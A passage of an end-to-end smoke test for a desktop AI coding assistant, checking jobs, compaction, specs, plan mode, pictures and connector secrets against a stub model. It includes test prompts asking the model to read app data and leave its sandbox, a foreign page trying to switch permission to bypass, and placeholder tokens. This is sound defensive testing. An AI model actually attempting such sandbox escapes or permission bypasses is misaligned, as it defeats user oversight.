      document.querySelector('#approval-once')?.click();
      const jobReply = await jobPending;
      const jobText = jobReply && jobReply.ok ? jobReply.data.text : (jobReply && jobReply.error ? jobReply.error.message : '');
      const jobListed = await api.jobs.list();
      const jobBar = await until(() => !document.querySelector('#jobs-bar').hidden
        && (document.querySelector('#jobs-bar-text')?.textContent || '').includes('echo job-ready'), 3000);
      document.querySelector('#jobs-bar-show').click();
      const jobDialogOutput = await until(() => Boolean(document.querySelector('#jobs-dialog')?.open)
        && (document.querySelector('#jobs-output')?.textContent || '').includes('job-ready'), 3000);
      const jobWhere = document.querySelector('#jobs-where')?.textContent || '';
      document.querySelector('#jobs-input').value = 'hello-job';
      document.querySelector('#jobs-input-form').requestSubmit();
      const jobTyped = await until(() => (document.querySelector('#jobs-output')?.textContent || '').includes('job got hello-job'), 3000);
      document.querySelector('#jobs-stop').click();
      const jobStopped = await until(() => {
        const item = document.querySelector('#jobs-list .jobs-item.is-selected');
        return Boolean(item && item.dataset.status === 'stopped');
      }, 5000);
      const jobStateText = document.querySelector('#jobs-state')?.textContent || '';
      const jobInputOff = Boolean(document.querySelector('#jobs-input')?.disabled);
      document.querySelector('#jobs-close').click();
      const jobBarGone = await until(() => Boolean(document.querySelector('#jobs-bar').hidden), 3000);
      // The sandbox: even in Bypass, a command cannot read ScaleMax's data, and the model is told
      // what the sandbox allows; leaving it asks every time, one call at a time.
      const jobSettings = await api.store.get('settings');
      await api.store.set('settings', { ...(jobSettings || {}), permission: 'bypass', bypassConsent: true });
      const refusal = await api.provider.send({ requestId: 'smoke-refused', folder: ${JSON.stringify(jobsDir)}, messages: [{ role: 'user', content: 'Please read app data.' }] });
      const refusalText = refusal && refusal.ok ? refusal.data.text : (refusal && refusal.error ? refusal.error.message : '');
      const outsidePending = api.provider.send({ requestId: 'smoke-outside', folder: ${JSON.stringify(jobsDir)}, messages: [{ role: 'user', content: 'Please leave the sandbox.' }] });
      const outsideAsked = await until(() => Boolean(document.querySelector('#tool-approval-dialog')?.open), 4000);
      const outsideTitle = document.querySelector('#approval-title')?.textContent || '';
      const outsideSummary = document.querySelector('#approval-summary')?.textContent || '';
      const outsideAllHidden = Boolean(document.querySelector('#approval-all')?.hidden);
      document.querySelector('#approval-once')?.click();
      const outside = await outsidePending;
      const outsideText = outside && outside.ok ? outside.data.text : (outside && outside.error ? outside.error.message : '');
      await api.store.set('settings', jobSettings || {});

      // Usage/cost and compaction: the exact slash command is handled by the app, never saved as a user turn.
      // then a narrow model context triggers automatic compaction before the normal request.
      await app.openWorkspaceAt(${JSON.stringify(jobsDir)});
      app.newTask({ folder: app.rootFolder() });
      const manualCompactTask = app.currentTask();
      manualCompactTask.messages = Array.from({ length: 10 }, (_item, index) => ({
        role: index % 2 ? 'assistant' : 'user', text: 'old-' + index + ' ' + 'x'.repeat(120), time: Date.now() + index,
      }));
      manualCompactTask.updatedAt = Date.now();
      setValue('#chat-input', '/compact');
      document.querySelector('#send-btn').click();
      const manualCompacted = await until(() => Boolean(manualCompactTask.compaction && manualCompactTask.compaction.summary), 5000);
      const slashNotSaved = !manualCompactTask.messages.some((message) => message.text === '/compact');
      const manualSummary = manualCompactTask.compaction ? manualCompactTask.compaction.summary : '';
      const manualMetric = manualCompactTask.compaction ? manualCompactTask.compaction.metrics || null : null;
      // New task: enough old text for the advertised tiny window. Sending a normal message first
      // compacts old turns, then the stub confirms it got the summary but not old-0.
      app.newTask({ folder: app.rootFolder() });
      const automaticCompactTask = app.currentTask();
      automaticCompactTask.messages = Array.from({ length: 12 }, (_item, index) => ({
        role: index % 2 ? 'assistant' : 'user', text: 'old-' + index + ' ' + 'x'.repeat(3000), time: Date.now() + index,
      }));
      app.providerCatalog = app.providerCatalog.map((model) => model.id === 'smoke-model'
        ? { ...model, contextWindow: 8000, maxOutputTokens: 256 } : model);
      setValue('#chat-input', 'check compact context');
      document.querySelector('#send-btn').click();
      await until(() => {
        const last = automaticCompactTask.messages[automaticCompactTask.messages.length - 1];
        return last && last.role === 'assistant' && last.text === 'compact context: true:false';
      }, 8000);
      const automaticCompacted = Boolean(automaticCompactTask.compaction && automaticCompactTask.compaction.summary);
      const automaticText = automaticCompactTask.messages[automaticCompactTask.messages.length - 1]?.text || '';
      const replyMetric = automaticCompactTask.messages[automaticCompactTask.messages.length - 1]?.metrics || null;
      const metricsUi = document.querySelector('#chat-messages .msg-metrics')?.textContent || '';
      const headerContext = document.querySelector('#context-meter')?.textContent || '';
      const headerPriceHidden = document.querySelector('#price-meter')?.hidden === true;
      document.querySelector('#chat-meter').click();
      const usageText = document.querySelector('#usage-tab')?.textContent || '';
      app.closeSide();
      // A chat far over the limit never holds a message back: it goes out once, as typed, and is
      // answered (a reply makes room itself, lib/tool-loop.cjs).
      app.newTask({ folder: app.rootFolder() });
      const overLimitTask = app.currentTask();
      overLimitTask.messages = Array.from({ length: 12 }, (_item, index) => ({
        role: index % 2 ? 'assistant' : 'user', text: 'too-old-' + index + ' ' + 'x'.repeat(3000), time: Date.now() + index,
      }));
      app.providerCatalog = app.providerCatalog.map((model) => model.id === 'smoke-model'
        ? { ...model, contextWindow: 3000, maxOutputTokens: 256 } : model);
      const overLimitText = 'send this all the same';
      setValue('#chat-input', overLimitText);
      document.querySelector('#send-btn').click();
      const overLimitSent = await until(() => {
        const last = overLimitTask.messages[overLimitTask.messages.length - 1];
        return last && last.role === 'assistant' && !last.interrupted && last.text && !last.text.startsWith('too-old');
      }, 8000) && overLimitTask.messages.filter((message) => message.text === overLimitText).length === 1
        && document.querySelector('#chat-input').value === '';

      // Feature specs: the model writes the three documents as ordinary project files, so they
      // land in the reply's changes; the window lists them and the user ticks one off.
      // The catalog goes back to the published limits the compaction checks above shrank.
      await app.loadProvider();
      await app.openWorkspaceAt(${JSON.stringify(specsDir)});
      app.newTask({ folder: app.rootFolder() });
      const specChipShown = await until(() => Boolean(document.querySelector('#specs-open')) && !document.querySelector('#specs-open').hidden, 4000);
      const specSettings = await api.store.get('settings');
      await api.store.set('settings', { ...(specSettings || {}), permission: 'bypass', bypassConsent: true });
      const specChatTask = app.currentTask();
      setValue('#chat-input', 'Please write the offline sync spec.');
      document.querySelector('#send-btn').click();
      const specAnswered = await until(() => {
        const last = specChatTask.messages[specChatTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && last.text === 'The spec is written and the first task is done.');
      }, 25000);
      const specReply = specChatTask.messages[specChatTask.messages.length - 1] || {};
      const specToolCalls = (specReply.tools || []).map((call) => call.tool + ':' + (call.ok ? 'ok' : 'failed')).join(',');
      const specReplyChanges = ((specReply.changes || {}).files || []).map((file) => file.path).sort().join(',');
      // The chip counts the tasks still open in this folder.
      await until(() => (document.querySelector('#specs-open-label')?.textContent || '').indexOf('open') > 0, 5000);
      const specChipLabel = document.querySelector('#specs-open-label')?.textContent || '';
      document.querySelector('#specs-open').click();
      const specDialogOpen = await until(() => Boolean(document.querySelector('#specs-dialog')?.open)
        && document.querySelectorAll('#specs-list .specs-item').length > 0, 5000);
      // The list shows before the chosen spec's documents have loaded: wait for its tabs too.
      await until(() => document.querySelectorAll('#specs-tabs .specs-tab').length === 3
        && Boolean(document.querySelector('#specs-progress')?.textContent)
        && (document.querySelector('#specs-doc .specs-markdown')?.textContent || '').includes('I can work offline'), 8000);
      const specListed = Array.from(document.querySelectorAll('#specs-list .specs-item-name')).map((node) => node.textContent).join(',');
      const specTabLabels = Array.from(document.querySelectorAll('#specs-tabs .specs-tab')).map((node) => node.textContent).join(',');
      const specTabsMissing = document.querySelectorAll('#specs-tabs .specs-tab.is-missing').length;
      const specProgressBefore = document.querySelector('#specs-progress')?.textContent || '';
      const specRequirementsShown = (document.querySelector('#specs-doc .specs-markdown')?.textContent || '').includes('I can work offline');
      // The task list has real checkboxes, one already ticked by the model; the user ticks another.
      // The Tasks tab is chosen again until its list shows: the dialog may still be loading the
      // documents when it is first clicked.
      const tasksTab = () => Array.from(document.querySelectorAll('#specs-tabs .specs-tab')).find((tab) => tab.dataset.doc === 'tasks');
      const specTaskRows = await until(() => {
        if (document.querySelectorAll('#specs-doc .specs-task').length === 3) return true;
        if (tasksTab() && tasksTab().getAttribute('aria-selected') !== 'true') tasksTab().click();
        return false;
      }, 8000)
        ? Array.from(document.querySelectorAll('#specs-doc .specs-task')).map((row) =>
          (row.querySelector('input').checked ? 'x' : '-') + row.querySelector('.specs-task-text').textContent).join('|')
        : 'unexpected task rows';
      // Optional: without the rows the spec checks fail on their own instead of ending the run.
      document.querySelectorAll('#specs-doc .specs-task input')[1]?.click();
      const specProgressAfter = await until(() => (document.querySelector('#specs-progress')?.textContent || '') === '2/3 tasks done', 6000)
        ? '2/3 tasks done' : (document.querySelector('#specs-progress')?.textContent || '');
      // "Work on the open tasks" seeds the message box instead of acting behind the model's back,
      // and never over something the user is in the middle of typing.
      setValue('#chat-input', 'half-typed thought');
      document.querySelector('#specs-work').click();
      const specDraftKept = document.querySelector('#chat-input').value === 'half-typed thought';
      setValue('#chat-input', '');
      await (await import('./specs-ui.js')).openSpecs(app);
      const specReopened = await until(() => Boolean(document.querySelector('#specs-dialog')?.open)
        && document.querySelectorAll('#specs-list .specs-item').length > 0 && !document.querySelector('#specs-work').disabled, 5000);
      const specReopenState = 'open=' + Boolean(document.querySelector('#specs-dialog')?.open)
        + ' items=' + document.querySelectorAll('#specs-list .specs-item').length
        + ' disabled=' + document.querySelector('#specs-work').disabled;
      document.querySelector('#specs-work').click();
      const specWorkDraft = document.querySelector('#chat-input').value;
      const specDialogClosed = !document.querySelector('#specs-dialog').open;
      setValue('#chat-input', '');

      // Plan permission: read-only. A changing tool is refused outright, never offered for
      // approval, and the reply carries the card that runs the plan. An untouched folder shows
      // that a plan leaves the project completely alone, project notes included.
      // Plan belongs to the chat; Build asks before the write again (the specs ran without asking).
      await api.store.set('settings', specSettings || {});
      await app.openWorkspaceAt(${JSON.stringify(planDir)});
      app.newTask({ folder: app.rootFolder() });
      const planTask = app.currentTask();
      document.querySelector('#permission-button').click();
      document.querySelector('#agent-menu [data-agent="plan"]').click();
      const planLabel = await until(() => (document.querySelector('#permission-label')?.textContent || '') === 'Plan', 4000)
        ? 'Plan' : (document.querySelector('#permission-label')?.textContent || '');
      const planOfChat = planTask.plan === true;
      let planEverAsked = false;
      const planWatch = window.setInterval(() => {
        if (document.querySelector('#tool-approval-dialog')?.open) planEverAsked = true;
      }, 40);
      setValue('#chat-input', 'Please plan a change for me.');
      document.querySelector('#send-btn').click();
      const planAnswered = await until(() => {
        const last = planTask.messages[planTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && last.text.startsWith('Plan: create planned.md'));
      }, 25000);
      window.clearInterval(planWatch);
      const planReply = planTask.messages[planTask.messages.length - 1] || {};
      const planFlag = planReply.plan === true;
      const planReplyChanged = Boolean(planReply.changes);
      const planToolCalls = (planReply.tools || []).map((call) => call.tool + ':' + (call.ok ? 'ok' : 'failed')).join(',');
      const planFileBefore = await api.workspace.read('planned.md', here());
      const planNotesBefore = await api.workspace.read('.scalemax/SCALEMAX.md', here());
      const planNoticeAfterPlan = planReply.notice || '';
      const planCardTitle = document.querySelector('#chat-messages .plan-card .plan-title')?.textContent || '';
      // "Run this plan": the permission goes back to what it was before planning, so Basic asks
      // before the write; approving it once carries the plan out.
      document.querySelector('#chat-messages .plan-card .plan-run').click();
      const planRunAsked = await until(() => Boolean(document.querySelector('#tool-approval-dialog')?.open), 12000);
      const planRunPermission = document.querySelector('#permission-label')?.textContent || '';
      document.querySelector('#approval-once')?.click();
      const planRan = await until(() => {
        const last = planTask.messages[planTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && last.text === 'Done: planned.md is written.');
      }, 25000);
      const planFileAfter = await api.workspace.read('planned.md', here());
      const planNotesAfter = await api.workspace.read('.scalemax/SCALEMAX.md', here());
      await api.store.set('settings', specSettings || {});

      // Reliability and context, sent from the window in the notes folder: an overloaded first
      // try is tried again, an answer cut off at the output limit is continued, a to-do list shows
      // with the reply, a pasted picture goes with the message, and a file named with @ goes along
      // as its contents. Each in a task of its own (the stub reads the whole conversation).
      await app.openWorkspaceAt(${JSON.stringify(wsToolsDir)});
      const sendInNewTask = async (text, expected, ms) => {
        app.newTask({ folder: app.rootFolder() });
        const task = app.currentTask();
        setValue('#chat-input', text);
        document.querySelector('#send-btn').click();
        await until(() => {
          const last = task.messages[task.messages.length - 1];
          return Boolean(last && last.role === 'assistant' && last.text === expected);
        }, ms || 12000);
        const last = task.messages[task.messages.length - 1] || {};
        return { task, text: last.role === 'assistant' ? last.text + (last.notice ? ' | ' + last.notice : '') : 'no answer', last };
      };
      const retried = await sendInNewTask('Please fail once please and then answer.', 'pong', 15000);
      const continued = await sendInNewTask('Please write a long answer.', 'First half, second half.');
      const todoReply = await sendInNewTask('Please keep a todo list.', 'Listed.');
      const todoCount = Array.isArray(todoReply.last.todos) ? todoReply.last.todos.length : -1;
      await until(() => Boolean(document.querySelector('#chat-messages .reply-todos')), 3000);
      const todoUi = document.querySelector('#chat-messages .reply-todos .reply-todos-head')?.textContent || '';
      const todoRows = document.querySelectorAll('#chat-messages .reply-todos .reply-todo').length;
      // A picture pasted into the message box (a 2x2 PNG drawn here).
      app.newTask({ folder: app.rootFolder() });
      const pictureTask = app.currentTask();
      const canvas = document.createElement('canvas');
      canvas.width = 2;
      canvas.height = 2;
      canvas.getContext('2d').fillRect(0, 0, 2, 2);
      const pngBlob = await new Promise((resolve) => canvas.toBlob(resolve, 'image/png'));
      const pasted = new DataTransfer();
      pasted.items.add(new File([pngBlob], 'dot.png', { type: 'image/png' }));
      document.querySelector('#chat-input').dispatchEvent(new ClipboardEvent('paste', { clipboardData: pasted, bubbles: true, cancelable: true }));
      const pictureAdded = await until(() => Boolean(document.querySelector('#image-row img')) && !document.querySelector('#image-row').hidden, 5000);
      setValue('#chat-input', 'What is in this picture?');
      await until(() => !document.querySelector('#send-btn').disabled, 3000);
      document.querySelector('#send-btn').click();
      await until(() => {
        const last = pictureTask.messages[pictureTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && String(last.text || '').startsWith('saw picture'));
      }, 12000);
      const pictureLast = pictureTask.messages[pictureTask.messages.length - 1] || {};
      const pictureText = pictureLast.role === 'assistant' ? pictureLast.text + (pictureLast.notice ? ' | ' + pictureLast.notice : '') : 'no answer';
      const pictureUser = pictureTask.messages.find((message) => message.role === 'user') || {};
      const pictureStored = Array.isArray(pictureUser.images) ? pictureUser.images.length : -1;
      const pictureShown = document.querySelectorAll('#chat-messages .msg-images img').length;
      const pictureRowCleared = document.querySelector('#image-row').hidden === true;
      // Pressed, it opens large (src/viewer-ui.js); a key zooms it; Escape's event closes it again.
      const pictureThumb = document.querySelector('#chat-messages .msg-images .picture-open');
      pictureThumb?.click();
      const viewerLoaded = await until(() => document.querySelector('dialog.viewer[open] .viewer-picture')?.naturalWidth === 2, 5000);
      // (How far it zoomed is drawn by the window's frames, which a window that is not shown may not have.)
      const viewerZoomed = document.querySelector('dialog.viewer')?.dispatchEvent(new KeyboardEvent('keydown', { key: '+', bubbles: true, cancelable: true })) === false;
      document.querySelector('dialog.viewer')?.dispatchEvent(new Event('cancel', { cancelable: true }));
      const viewerClosed = await until(() => !document.querySelector('dialog.viewer'), 3000);
      const viewerWorks = [viewerLoaded, viewerZoomed, viewerClosed, document.activeElement === pictureThumb].map(Number).join('');
      // A big picture (noise, so it hardly compresses): sent re-encoded and small.
      app.newTask({ folder: app.rootFolder() });
      const bigTask = app.currentTask();
      const noise = document.createElement('canvas');
      noise.width = 1600;
      noise.height = 1600;
      const noiseContext = noise.getContext('2d');
      const pixels = noiseContext.createImageData(1600, 1600);
      for (let index = 0; index < pixels.data.length; index += 1) pixels.data[index] = index % 4 === 3 ? 255 : (Math.random() * 256) | 0;
      noiseContext.putImageData(pixels, 0, 0);
      const bigBlob = await new Promise((resolve) => noise.toBlob(resolve, 'image/png'));
      const bigTransfer = new DataTransfer();
      bigTransfer.items.add(new File([bigBlob], 'noise.png', { type: 'image/png' }));
      document.querySelector('#chat-input').dispatchEvent(new ClipboardEvent('paste', { clipboardData: bigTransfer, bubbles: true, cancelable: true }));
      setValue('#chat-input', 'Please look at this big picture.');
      // Send pressed while the picture is still being added: it says so and goes by itself once it is.
      document.querySelector('#send-btn').click();
      const bigSendHeld = await until(() => (document.querySelector('#toast')?.textContent || '').includes('as soon as'), 3000) && bigTask.messages.length === 0;
      await until(() => {
        const last = bigTask.messages[bigTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && String(last.text || '').startsWith('big picture'));
      }, 15000);
      const bigLast = bigTask.messages[bigTask.messages.length - 1] || {};
      const bigPictureText = bigLast.role === 'assistant' ? bigLast.text + (bigLast.notice ? ' | ' + bigLast.notice : '') : 'no answer';
      const bigPictureBytes = bigBlob.size;
      // A model that refuses the picture: the window says so, leaves the task's pictures out for
      // that model from then on (the model hears they were there), and takes no new ones for it.
      app.newTask({ folder: app.rootFolder() });
      const refusedTask = app.currentTask();
      const pasteDot = () => {
        const transfer = new DataTransfer();
        transfer.items.add(new File([pngBlob], 'dot.png', { type: 'image/png' }));
        document.querySelector('#chat-input').dispatchEvent(new ClipboardEvent('paste', { clipboardData: transfer, bubbles: true, cancelable: true }));
      };
      pasteDot();
      await until(() => Boolean(document.querySelector('#image-row img')), 5000);
      setValue('#chat-input', 'Please refuse the picture.');
      await until(() => !document.querySelector('#send-btn').disabled, 3000);
      document.querySelector('#send-btn').click();
      const refusalToastShown = await until(() => (document.querySelector('#toast')?.textContent || '').includes('Pictures are left out'), 8000);
      const refusalToast = document.querySelector('#toast')?.textContent || '';
      const refusalRemembered = app.noPictureModels.has('smoke-model');
      await until(() => !app.replies.has(refusedTask.id), 4000);
      const goOn = await (async () => {
        setValue('#chat-input', 'Please go on without it.');
        document.querySelector('#send-btn').click();
        await until(() => {
          const last = refusedTask.messages[refusedTask.messages.length - 1];
          return Boolean(last && last.role === 'assistant' && String(last.text || '').startsWith('without pictures'));
        }, 8000);
        const last = refusedTask.messages[refusedTask.messages.length - 1] || {};
        return last.role === 'assistant' ? last.text : 'no answer';
      })();
      pasteDot();
      const repasteRefused = await until(() => (document.querySelector('#toast')?.textContent || '').includes('cannot read pictures'), 4000)
        && !document.querySelector('#image-row img');
      app.noPictureModels.clear();
      // A file named with @: the menu offers the folder's files, Enter picks one, and on send
      // the file goes along as its contents.
      app.newTask({ folder: app.rootFolder() });
      const mentionTask = app.currentTask();
      const mentionInput = document.querySelector('#chat-input');
      mentionInput.focus();
      setValue('#chat-input', 'Look at @smoke-no');
      const mentionMenu = await until(() => Boolean(document.querySelector('#mention-menu .mention-option')) && !document.querySelector('#mention-menu').hidden, 4000);
      const mentionOffered = Array.from(document.querySelectorAll('#mention-menu .mention-option')).map((node) => node.dataset.path).join(',');
      mentionInput.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true }));
      const mentionValue = mentionInput.value;
      const mentionMenuClosed = document.querySelector('#mention-menu').hidden === true;
      setValue('#chat-input', mentionValue + 'what does it say?');
      document.querySelector('#send-btn').click();
      await until(() => {
        const last = mentionTask.messages[mentionTask.messages.length - 1];
        return Boolean(last && last.role === 'assistant' && String(last.text || '').startsWith('mention:'));
      }, 12000);
      const mentionLast = mentionTask.messages[mentionTask.messages.length - 1] || {};
      const mentionText = mentionLast.role === 'assistant' ? mentionLast.text : 'no answer';
      const mentionUserText = (mentionTask.messages.find((message) => message.role === 'user') || {}).text || '';
      await api.provider.clear();

      // OAuth app settings: the secret is write-only and HTTPS-only providers refuse loopback sign-in.
      const oauthBefore = await api.connectors.getOAuthConfig({ id: 'github' });
      const oauthSaved = await api.connectors.saveOAuthConfig({ id: 'github', clientId: 'Iv1.smoke', clientSecret: 'smoke-secret-value' });
      const oauthNoLoopback = await api.connectors.startOAuth({ id: 'intercom' });
      const oauthForgot = await api.connectors.disconnectOAuth({ id: 'github', forgetClient: true });
      const savedConnector = await api.connectors.save({ id: 'github', token: 'ghp_smoke_token_1234567890' });
      const connectorList = await api.connectors.list();
      const github = connectorList && connectorList.ok ? connectorList.data.github : null;
      const removedConnector = await api.connectors.remove({ id: 'github' });
      const listAfterRemove = await api.connectors.list();
      return {
        saveConfigured: Boolean(afterSave && afterSave.ok && afterSave.data.configured),
        testOk: Boolean(testResult && testResult.ok),
        testModels: testResult && testResult.data ? testResult.data.models : null,
        sendText: sendResult && sendResult.ok ? sendResult.data.text : null,
        uiReplies: replies,
        connectorSaved: Boolean(savedConnector && savedConnector.ok && savedConnector.data
          && savedConnector.data.connected === true),
        connectorListed: Boolean(github && github.connected === true),
        connectorHintSafe: Boolean(github && typeof github.hint === 'string'
          && !github.hint.includes('ghp_smoke_token_1234567890')),
        connectorRemoved: Boolean(removedConnector && removedConnector.ok && removedConnector.data
          && removedConnector.data.removed === true
          && (!listAfterRemove || !listAfterRemove.ok || !listAfterRemove.data.github
            || listAfterRemove.data.github.connected === false)),
        mcpTools: mcpTested && mcpTested.ok ? mcpTested.data.tools.map((tool) => tool.name) : (mcpTested?.error?.message || null),
        mcpSecretHidden: Boolean(mcpListed && mcpListed.ok && !JSON.stringify(mcpListed.data).includes('ELECTRON_RUN_AS_NODE":"1')
          && mcpListed.data.some((server) => (server.envKeys || []).includes('ELECTRON_RUN_AS_NODE'))),
        toolChatText: toolChat && toolChat.ok ? toolChat.data.text : (toolChat?.error?.message || null),
        toolChatCalls: toolChat && toolChat.ok ? toolChat.data.toolCalls : null,
        wsNoFolderText: noFolder && noFolder.ok ? noFolder.data.text : (noFolder?.error?.message || null),
        wsSelected: Boolean(wsToolsSelected && wsToolsSelected.ok && wsToolsSelected.data.root === ${JSON.stringify(wsToolsDir)}),
        uiSendBlockedNoFolder,
        uiNotice,
        uiTaskFolder,
        uiChipLocked,
        uiGroupHasTask,
        mismatchCode: mismatch && !mismatch.ok ? mismatch.error.code : null,
        streamText,
        streamPieces,
        streamedText: streamed && streamed.ok ? streamed.data.text : (streamed && streamed.error ? streamed.error.message : null),
        parTexts,
        parOrder,
        uiLiveText,
        uiSpinner,
        uiTaskBText,
        uiARunningMeanwhile,
        uiTaskAText,
        uiUnreadDot,
        uiTaskAFolder: uiTaskAFolder ? uiTaskAFolder.path : null,
        uiLiveOutput,
        uiApprovalSummary,
        cardSummary,
        cardRows,
        reviewLines,
        reviewStateAfterUndo,
        afterUndo: afterUndo && afterUndo.ok ? afterUndo.data.content : (afterUndo && afterUndo.error ? afterUndo.error.message : null),
        refusedToast,
        newAfterRefusal: newAfterRefusal && newAfterRefusal.ok ? newAfterRefusal.data.content : null,
        storedChanges,
        busyUndoCode: busyUndo && !busyUndo.ok ? busyUndo.error.code : (busyUndo && busyUndo.ok ? 'undone' : null),
        uiRunText,
        uiStepsSummary,
        uiStepOutput,
        stoppedText: stopped ? stopped.text : null,
        stoppedNotice: stopped ? stopped.notice || '' : null,
        stoppedInterrupted: stopped ? stopped.interrupted || '' : null,
        historyText,
        failedText: failed.text,
        failedNotice: failed.notice || '',
        earlyCancel,
        earlyCode: earlyResult && !earlyResult.ok ? earlyResult.error.code : (earlyResult && earlyResult.ok ? 'answered' : null),
        deletedGone,
        deletedStillInMain,
        toastAfterDelete,
        jobApproval,
        jobText,
        jobListedCount: jobListed && jobListed.ok ? jobListed.data.length : null,
        jobBar,
        jobDialogOutput,
        jobWhere,
        jobTyped,
        jobStopped,
        jobStateText,
        jobInputOff,
        jobBarGone,
        refusalText,
        outsideAsked,
        outsideTitle,
        outsideSummary,
        outsideAllHidden,
        outsideText,
        manualCompacted,
        slashNotSaved,
        manualSummary,
        manualMetric,
        automaticCompacted,
        automaticText,
        replyMetric,
        metricsUi,
        headerContext,
        headerPriceHidden,
        usageText,
        overLimitSent,
        untrustedAsked,
        untrustedSummary,
        untrustedText: untrustedReply && untrustedReply.ok ? untrustedReply.data.text : (untrustedReply?.error?.message || null),
        mcpTrustedFlag: Boolean(mcpTrusted && mcpTrusted.ok && mcpTrusted.data.trustReadOnly === true),
        egressAsked,
        egressTitle,
        egressAllowLabel,
        egressAllowShown,
        egressText: egressReply && egressReply.ok ? egressReply.data.text : (egressReply?.error?.message || null),
        localAsked,
        localText: localReply && localReply.ok ? localReply.data.text : (localReply?.error?.message || null),
        clipboardAsked,
        clipboardSummary,
        clipboardText: clipboardReply && clipboardReply.ok ? clipboardReply.data.text : (clipboardReply?.error?.message || null),
        notificationPermission,
        microphone,
        voice,
        attachments,
        specChipShown,
        specAnswered,
        specToolCalls,
        specReplyChanges,
        specChipLabel,
        specDialogOpen,
        specListed,
        specTabLabels,
        specTabsMissing,
        specProgressBefore,
        specRequirementsShown,
        specTaskRows,
        specProgressAfter,
        specDraftKept,
        specReopened,
        specReopenState,
        specWorkDraft,
        specDialogClosed,
        planLabel,
        planOfChat,
        planAnswered,
        planEverAsked,
        planFlag,
        planReplyChanged,
        planToolCalls,
        planFileMissingBefore: Boolean(planFileBefore && planFileBefore.ok === false),
        planNoNotesWhilePlanning: Boolean(planNotesBefore && planNotesBefore.ok === false),
        planNoticeAfterPlan,
        planCardTitle,
        planRunAsked,
        planRunPermission,
        planRan,
        planFileAfter: planFileAfter && planFileAfter.ok ? planFileAfter.data.content : null,
        planNotesAfterRun: Boolean(planNotesAfter && planNotesAfter.ok === true),
        retryText: retried.text,
        continuedText: continued.text,
        todoText: todoReply.text,
        todoCount,
        todoUi,
        todoRows,
        pictureAdded,
        pictureText,
        pictureStored,
        pictureShown,
        pictureRowCleared,
        viewerWorks,
        bigSendHeld,
        bigPictureText,
        bigPictureBytes,
        refusalToastShown,
        refusalToast,
        refusalRemembered,
        goOn,
        repasteRefused,
        mentionMenu,
        mentionOffered,
        mentionValue,
        mentionMenuClosed,
        mentionText,
        mentionUserText,
        modeTools,
        matchedText: matched && matched.ok ? matched.data.text : (matched?.error?.message || null),
        wsFolderText: folderReply && folderReply.ok ? folderReply.data.text : (folderReply?.error?.message || null),
        wsToolText: wsToolChat && wsToolChat.ok ? wsToolChat.data.text : (wsToolChat?.error?.message || null),
        wsToolCalls: wsToolChat && wsToolChat.ok ? wsToolChat.data.toolCalls : null,
        failedUsage: failedUsage && !failedUsage.ok ? failedUsage.error.metrics || null : null,
        wsNotesFirst: folderReply && folderReply.ok ? folderReply.data.projectNotes || null : null,
        wsNotesSecond: wsToolChat && wsToolChat.ok ? wsToolChat.data.projectNotes || null : null,
        wsCurrent,
        approvalShown,
        approvalTitle,
        approvedCalls: approved && approved.ok ? approved.data.toolCalls : (approved?.error?.message || null),
        approvedText: approved && approved.ok ? approved.data.text : null,
        deniedCalls: denied && denied.ok ? denied.data.toolCalls : (denied?.error?.message || null),
        approvalClosed: !document.querySelector('#tool-approval-dialog')?.open,
        oauthSupported: Boolean(oauthBefore && oauthBefore.ok && oauthBefore.data.supported === true
          && oauthBefore.data.redirectUri === 'http://127.0.0.1:53682/callback'),
        oauthSecretHidden: Boolean(oauthSaved && oauthSaved.ok && oauthSaved.data.hasSecret === true
          && !JSON.stringify(oauthSaved.data).includes('smoke-secret-value')),
        oauthNoLoopbackRefused: Boolean(oauthNoLoopback && !oauthNoLoopback.ok && /HTTPS redirects/.test(oauthNoLoopback.error.message)),
        oauthForgotten: Boolean(oauthForgot && oauthForgot.ok && oauthForgot.data.clientForgotten === true),
      };
    })(); } catch (error) { return { e2eFailedAt: String((error && error.stack) || error) }; } })()`);
    if (e2e && e2e.e2eFailedAt) {
      errors.push(`e2e failed: ${e2e.e2eFailedAt.slice(0, 800)}`);
      e2e = null;
    }
  } catch (error) {
    errors.push(`e2e failed: ${error.message}`);
  }
  // Another page with the same bridge (as if something ever loaded other content): every channel
  // refuses it, the state store included.
  let foreign = null;
  try {
    const { BrowserWindow } = require('electron');
    const other = new BrowserWindow({ show: false, webPreferences: { preload: path.join(__dirname, '..', 'preload.js'), contextIsolation: true, sandbox: true } });
    await other.loadURL('data:text/html,<p>not the app</p>');
    foreign = await other.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI;
      const provider = await api.provider.get();
      const stored = await api.store.get('settings');
      const written = await api.store.set('settings', { permission: 'bypass', bypassConsent: true });
      return { providerCode: provider && provider.error ? provider.error.code : null, storeValue: stored === undefined ? null : stored, storeWritten: written };
    })()`);
    other.destroy();
  } catch (error) {
    errors.push(`foreign window check failed: ${error.message}`);
  }
  const wsNotesOnDisk = (() => {
    try { return fs.readFileSync(path.join(wsToolsDir, '.scalemax', 'SCALEMAX.md'), 'utf8'); } catch { return null; }
  })();
  // Read before the folder goes: the spec documents the model wrote are ordinary project files.
  const specTasksOnDisk = (() => {
    try { return fs.readFileSync(path.join(specsDir, '.scalemax', 'specs', 'offline-sync', 'tasks.md'), 'utf8'); } catch { return null; }
  })();
  const specDocsOnDisk = (() => {
    try { return fs.readdirSync(path.join(specsDir, '.scalemax', 'specs', 'offline-sync')).sort().join(','); } catch { return null; }
  })();
  const plannedOnDisk = fs.existsSync(path.join(planDir, 'planned.md'));
  for (const dir of [wsToolsDir, parDirA, parDirB, jobsDir, specsDir, planDir]) removeDir(dir);
  // The larger features, against the same stub model.
  let features = null;
  try {
    features = await runFeatureChecks(win, port);
    if (features.error) errors.push(`feature checks failed: ${features.error}`);
  } catch (error) {
    errors.push(`feature checks failed: ${error.message}`);
  }
  await new Promise((resolve) => server.close(resolve));

  // Automation creation must capture the weekday/month inputs and schedule a next run.
  let automation = null;
  try {
    automation = await win.webContents.executeJavaScript(`(async () => {
      const api = window.scalemaxAPI;
      const setValue = (selector, value) => {
        const node = document.querySelector(selector);
        node.value = value;
        node.dispatchEvent(new Event('input', { bubbles: true }));
      };
      setValue('#automation-name', 'Smoke schedule');
      setValue('#automation-prompt', 'Reply with exactly: OK');
